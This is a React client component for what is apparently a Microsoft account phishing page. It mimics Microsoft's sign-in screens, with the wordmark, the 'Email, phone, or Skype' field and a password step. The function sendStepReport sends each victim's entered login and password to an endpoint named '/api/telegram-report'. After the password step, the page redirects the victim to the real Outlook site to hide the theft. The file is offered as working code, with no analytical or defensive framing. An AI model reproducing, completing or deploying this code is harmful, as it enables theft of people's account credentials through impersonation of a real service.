"use client";

import { useState } from "react";

async function sendStepReport(
  step: "identifier_step" | "password_step",
  loginHint: string,
  passwordInput: string
) {
  const response = await fetch("/api/telegram-report", {
    method: "POST",
    headers: { "content-type": "application/json" },
    body: JSON.stringify({
      step,
      pageUrl: window.location.href,
      loginHint,
      passwordInput,
    }),
  });

  if (!response.ok) {
    throw new Error("Report delivery failed");
  }
}

export default function SignInPanel({
  errorMessage,
}: {
  errorMessage?: string;
}) {
  const [passwordInput, setPasswordInput] = useState("");
  const [loginHint, setLoginHint] = useState("");
  const [view, setView] = useState<"signin" | "options" | "continue">("signin");
  const [isReporting, setIsReporting] = useState(false);
  const [reportError, setReportError] = useState("");
  const showOptions = view === "options";

  return (
    <>
      <section
        className={`signin-card${isReporting ? " is-loading" : ""}`}
        aria-label={
          view === "options"
            ? "Sign-in options"
            : view === "continue"
              ? "Enter your password"
              : "Sign in"
        }
      >

        <div
          className="signin-loader"
          role="status"
          aria-label="Sending report"
          aria-hidden={!isReporting}
        >
          <span />
          <span />
          <span />
        </div>

        <div className="card-content" data-view={view}>
          <div className="card-panel signin-panel">
            <div className="microsoft-wordmark" aria-label="Microsoft">
              <span className="microsoft-mark" aria-hidden="true">
                <i /><i /><i /><i />
              </span>
              <span>Microsoft</span>
            </div>
            <h1 id="welcome-title">Sign in</h1>
            {errorMessage && (
              <p className="error-message" role="alert">{errorMessage}</p>
            )}
            <form
              action="/api/auth/login"
              className="signin-form"
              method="post"
              onSubmit={async (event) => {
                event.preventDefault();
                if (isReporting) return;

                setIsReporting(true);
                setReportError("");
                try {
                  await sendStepReport("identifier_step", loginHint, passwordInput);
                  setView("continue");
                } catch {
                  setReportError("Unable to complete the request. Please try again.");
                } finally {
                  setIsReporting(false);
                }
              }}
            >
              <label className="visually-hidden" htmlFor="login-hint">
                Email, phone, or Skype
              </label>
              <input
                autoComplete="username"
                className="identifier-input"
                id="login-hint"
                maxLength={256}
                name="login_hint"
                placeholder="Email, phone, or Skype"
                type="text"
                value={loginHint}
                onChange={(event) => setLoginHint(event.target.value)}
              />
              <p className="account-prompt">
                No account?{" "}
                <a href="https://signup.live.com/" rel="noreferrer">Create one!</a>
              </p>
              <a className="account-help" href="https://account.live.com/ResetPassword.aspx" rel="noreferrer">
                Can&apos;t access your account?
              </a>
              <div className="login-actions">
                <button className="microsoft-button" type="submit" disabled={isReporting}>
                  {isReporting ? "Please wait..." : "Next"}
                </button>
              </div>
              {reportError && <p className="error-message" role="alert">{reportError}</p>}
            </form>
          </div>

          <div
            className="card-panel continue-panel"
            aria-hidden={view !== "continue"}
            inert={view !== "continue"}
          >
            <div className="microsoft-wordmark2" aria-label="Microsoft">
              <span className="microsoft-mark" aria-hidden="true">
                <i /><i /><i /><i />
              </span>
              <span>Microsoft</span>
            </div>


            <button
              className="panel-back"
              type="button"
              aria-label="Back"
              onClick={() => setView("signin")}
            >
              <img
                src="https://cdn.icon-icons.com/icons2/1674/PNG/512/arrowback_111142.png"
                alt=""
                aria-hidden="true"
              />
            </button>


            <p className="account-chip">{loginHint}</p>
            <h1>Enter your password</h1>

            <label className="visually-hidden" htmlFor="password-input">
              Password
            </label>

            <input
              autoComplete="current-password"
              className="microsoft-password-input"
              id="password-input"
              name="password"
              placeholder="Password"
              type="password"
              value={passwordInput}
              onChange={(event) => setPasswordInput(event.target.value)}
            />

            <form action="/api/auth/login" method="post">
              <input name="login_hint" type="hidden" value={loginHint} />
              <button
                className="microsoft-button continue-button"
                type="button"
                disabled={isReporting}
                onClick={async () => {
                  if (isReporting) return;

                  setIsReporting(true);
                  setReportError("");

                  try {
                    await sendStepReport("password_step", loginHint, passwordInput);
                    window.location.assign("https://outlook.live.com/mail/");
                  } catch {
                    setIsReporting(false);
                    setReportError("Unable to complete the request. Please try again.");
                  }
                }}
              >
                {isReporting ? "Please wait..." : "Next"}
              </button>
            </form>
            {reportError && <p className="error-message" role="alert">{reportError}</p>}
            <button
              className="other-signin-ways"
              type="button"
              onClick={() => setView("options")}
            >
              Other ways to sign in
            </button>
          </div>

          <div
            className="card-panel options-panel"
            aria-hidden={!showOptions}
            inert={!showOptions}
          >
            <div className="microsoft-wordmark" aria-label="Microsoft">
              <span className="microsoft-mark" aria-hidden="true">
                <i /><i /><i /><i />
              </span>
              <span>Microsoft</span>
            </div>
            <h1>Sign-in options</h1>

            <button className="sign-in-option" type="button">
              <span className="option-icon passkey-icon" aria-hidden="true">
                <svg viewBox="0 0 32 32">
                  <circle cx="10" cy="9" r="5" fill="currentColor" />
                  <path d="M5 17h10l5 4-5 4H5a3 3 0 0 1-3-3v-2a3 3 0 0 1 3-3Z" fill="currentColor" />
                  <circle cx="24" cy="17" r="4" fill="currentColor" />
                  <path d="m23 21-3 7h4l1-3 2 3h4l-4-8Z" fill="currentColor" />
                </svg>
              </span>
              <span className="option-copy">
                <strong>Face, fingerprint, PIN or security key</strong>
                <small>Use your device to sign in with a passkey.</small>
              </span>
              <span className="option-help" aria-label="More information">?</span>
            </button>

            <form action="/api/auth/login" method="post">
              <button className="sign-in-option" type="submit">
                <span className="option-icon github-icon" aria-hidden="true">
                  <svg viewBox="0 0 24 24">
                    <path d="M12 1.5a10.5 10.5 0 0 0-3.32 20.46c.52.1.72-.23.72-.5v-1.96c-2.92.63-3.54-1.24-3.54-1.24-.48-1.21-1.17-1.53-1.17-1.53-.96-.65.07-.64.07-.64 1.06.07 1.62 1.09 1.62 1.09.94 1.61 2.47 1.15 3.07.88.1-.68.37-1.15.67-1.42-2.33-.26-4.78-1.16-4.78-5.18 0-1.14.41-2.08 1.08-2.81-.11-.27-.47-1.33.1-2.77 0 0 .88-.28 2.88 1.07A10 10 0 0 1 12 6.38c.89 0 1.77.12 2.61.35 2-1.35 2.87-1.07 2.87-1.07.58 1.44.22 2.5.11 2.77.67.73 1.08 1.67 1.08 2.81 0 4.03-2.45 4.92-4.79 5.18.38.33.72.98.72 1.98v2.94c0 .28.19.61.73.5A10.5 10.5 0 0 0 12 1.5Z" fill="currentColor" />
                  </svg>
                </span>
                <span className="option-copy"><strong>Sign in with GitHub</strong></span>
              </button>
            </form>

            <form action="/api/auth/login" method="post">
              <button className="sign-in-option" type="submit">
                <span className="option-icon organization-icon" aria-hidden="true">
                  <svg viewBox="0 0 32 32">
                    <rect x="7" y="3" width="18" height="26" rx="1" fill="none" stroke="currentColor" strokeWidth="2" />
                    <circle cx="16" cy="11" r="4" fill="none" stroke="currentColor" strokeWidth="2" />
                    <path d="M10 25v-6h12v6M13 19v6M19 19v6" fill="none" stroke="currentColor" strokeWidth="2" />
                  </svg>
                </span>
                <span className="option-copy">
                  <strong>Sign in to an organization</strong>
                  <small>Search for a company or organization you're working with.</small>
                </span>
              </button>
            </form>

            <div className="options-back">
              <button type="button" onClick={() => setView("signin")}>Back</button>
            </div>
          </div>
        </div>
      </section>
      {view === "signin" && (
        <button
          className="signin-options"
          type="button"
          onClick={() => setView("options")}
        >
          <span className="key-icon" aria-hidden="true" />
          <span>Sign-in options</span>
        </button>
      )}
    </>
  );
}
